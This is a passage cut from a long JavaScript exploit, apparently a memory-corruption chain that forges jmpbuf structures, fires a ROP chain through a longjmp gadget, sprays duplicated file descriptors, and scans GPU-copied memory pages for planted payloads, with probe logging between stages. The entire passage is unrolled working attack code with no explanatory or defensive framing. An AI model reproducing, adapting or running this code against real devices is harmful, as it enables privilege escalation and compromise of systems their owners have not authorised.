      p12_setup_gpu_copy(p12fdPageVa(247), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[247] = ss;
      if (ss.pays > 0) p12fdPayPages.push(247);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(248), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[248] = ss;
      if (ss.pays > 0) p12fdPayPages.push(248);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(249), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[249] = ss;
      if (ss.pays > 0) p12fdPayPages.push(249);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(250), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[250] = ss;
      if (ss.pays > 0) p12fdPayPages.push(250);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(251), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[251] = ss;
      if (ss.pays > 0) p12fdPayPages.push(251);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(252), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[252] = ss;
      if (ss.pays > 0) p12fdPayPages.push(252);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(253), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[253] = ss;
      if (ss.pays > 0) p12fdPayPages.push(253);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(254), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[254] = ss;
      if (ss.pays > 0) p12fdPayPages.push(254);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(255), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[255] = ss;
      if (ss.pays > 0) p12fdPayPages.push(255);
      probePost('p12fd-scan-progress', 'p=255|payPages=' + p12fdPayPages.length);
    }
    if (p12fdPayPages.r) probePost('p12fd-retry1-scan', 'payPages=' + p12fdPayPages.length);
    p12fdPayPages.r = p12fdPayPages.length === 0;
    if (p12fdPayPages.r) {
      probePre('p12fd-retry2-start');
      p12fdBuildDup(450, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt2-t1');
      p12fdBuildDup(450, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt2-t2');
      p12fdBuildDup(450, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt2-t3');
      p12fdBuildDup(450, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt2-t4');
      p12fdBuildDup(450, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt2-t5');
      p12fdBuildDup(450, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt2-t6');
      p12fdBuildDup(450, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt2-t7');
      p12fdBuildDup(450, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt2-t8');
      p12fdBuildDup(450, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt2-t9');
      p12fdBuildDup(47, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt2-t10');
      p12_frame(6, 12, 0, 0, 0, 0, 0);
      seed_result(RESULT_OFF);
      seed_result(SIGFAIL_OFF);
      setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt2-t11');
      probePost('p12fd-retry-grow2', `last=0x${hex32(stage_view.getUint32(RESULT_OFF + 4, true))}${hex32(stage_view.getUint32(RESULT_OFF, true))}`);
      p12fdPayPages.maxK = 24;
      p12fdPayPages.maxFd = 0x2000;
      p12fdPayPages.length = 0;
      p12WaitNs = 50000000;
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(0), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[0] = ss;
      if (ss.pays > 0) p12fdPayPages.push(0);
      probePost('p12fd-scan-progress', 'p=0|payPages=' + p12fdPayPages.length);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(1), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[1] = ss;
      if (ss.pays > 0) p12fdPayPages.push(1);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(2), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[2] = ss;
      if (ss.pays > 0) p12fdPayPages.push(2);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(3), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[3] = ss;
      if (ss.pays > 0) p12fdPayPages.push(3);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(4), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[4] = ss;
      if (ss.pays > 0) p12fdPayPages.push(4);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(5), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[5] = ss;
      if (ss.pays > 0) p12fdPayPages.push(5);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(6), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[6] = ss;
      if (ss.pays > 0) p12fdPayPages.push(6);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(7), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[7] = ss;
      if (ss.pays > 0) p12fdPayPages.push(7);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(8), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[8] = ss;
      if (ss.pays > 0) p12fdPayPages.push(8);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(9), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[9] = ss;
      if (ss.pays > 0) p12fdPayPages.push(9);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(10), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[10] = ss;
      if (ss.pays > 0) p12fdPayPages.push(10);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(11), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[11] = ss;
      if (ss.pays > 0) p12fdPayPages.push(11);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(12), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[12] = ss;
      if (ss.pays > 0) p12fdPayPages.push(12);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(13), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[13] = ss;
      if (ss.pays > 0) p12fdPayPages.push(13);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(14), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[14] = ss;
      if (ss.pays > 0) p12fdPayPages.push(14);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(15), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[15] = ss;
      if (ss.pays > 0) p12fdPayPages.push(15);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(16), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[16] = ss;
      if (ss.pays > 0) p12fdPayPages.push(16);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(17), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[17] = ss;
      if (ss.pays > 0) p12fdPayPages.push(17);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(18), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[18] = ss;
      if (ss.pays > 0) p12fdPayPages.push(18);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(19), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[19] = ss;
      if (ss.pays > 0) p12fdPayPages.push(19);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(20), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[20] = ss;
      if (ss.pays > 0) p12fdPayPages.push(20);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(21), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[21] = ss;
      if (ss.pays > 0) p12fdPayPages.push(21);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(22), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[22] = ss;
      if (ss.pays > 0) p12fdPayPages.push(22);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(23), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[23] = ss;
      if (ss.pays > 0) p12fdPayPages.push(23);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(24), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[24] = ss;
      if (ss.pays > 0) p12fdPayPages.push(24);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(25), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[25] = ss;
      if (ss.pays > 0) p12fdPayPages.push(25);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(26), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[26] = ss;
      if (ss.pays > 0) p12fdPayPages.push(26);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(27), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[27] = ss;
      if (ss.pays > 0) p12fdPayPages.push(27);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(28), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[28] = ss;
      if (ss.pays > 0) p12fdPayPages.push(28);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(29), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[29] = ss;
      if (ss.pays > 0) p12fdPayPages.push(29);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(30), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[30] = ss;
      if (ss.pays > 0) p12fdPayPages.push(30);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(31), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[31] = ss;
      if (ss.pays > 0) p12fdPayPages.push(31);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(32), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[32] = ss;
      if (ss.pays > 0) p12fdPayPages.push(32);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(33), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[33] = ss;
      if (ss.pays > 0) p12fdPayPages.push(33);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(34), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[34] = ss;
      if (ss.pays > 0) p12fdPayPages.push(34);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(35), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[35] = ss;
      if (ss.pays > 0) p12fdPayPages.push(35);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(36), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[36] = ss;
      if (ss.pays > 0) p12fdPayPages.push(36);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(37), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[37] = ss;
      if (ss.pays > 0) p12fdPayPages.push(37);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(38), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[38] = ss;
      if (ss.pays > 0) p12fdPayPages.push(38);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(39), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[39] = ss;
      if (ss.pays > 0) p12fdPayPages.push(39);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(40), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[40] = ss;
      if (ss.pays > 0) p12fdPayPages.push(40);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(41), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[41] = ss;
      if (ss.pays > 0) p12fdPayPages.push(41);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(42), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[42] = ss;
      if (ss.pays > 0) p12fdPayPages.push(42);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(43), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[43] = ss;
      if (ss.pays > 0) p12fdPayPages.push(43);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(44), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[44] = ss;
      if (ss.pays > 0) p12fdPayPages.push(44);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(45), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[45] = ss;
      if (ss.pays > 0) p12fdPayPages.push(45);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(46), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[46] = ss;
      if (ss.pays > 0) p12fdPayPages.push(46);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(47), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[47] = ss;
      if (ss.pays > 0) p12fdPayPages.push(47);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(48), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[48] = ss;
      if (ss.pays > 0) p12fdPayPages.push(48);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(49), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[49] = ss;
      if (ss.pays > 0) p12fdPayPages.push(49);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(50), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[50] = ss;
      if (ss.pays > 0) p12fdPayPages.push(50);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(51), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[51] = ss;
      if (ss.pays > 0) p12fdPayPages.push(51);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(52), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[52] = ss;
      if (ss.pays > 0) p12fdPayPages.push(52);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(53), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[53] = ss;
      if (ss.pays > 0) p12fdPayPages.push(53);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(54), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[54] = ss;
      if (ss.pays > 0) p12fdPayPages.push(54);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(55), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[55] = ss;
      if (ss.pays > 0) p12fdPayPages.push(55);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(56), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[56] = ss;
      if (ss.pays > 0) p12fdPayPages.push(56);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(57), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[57] = ss;
      if (ss.pays > 0) p12fdPayPages.push(57);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(58), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[58] = ss;
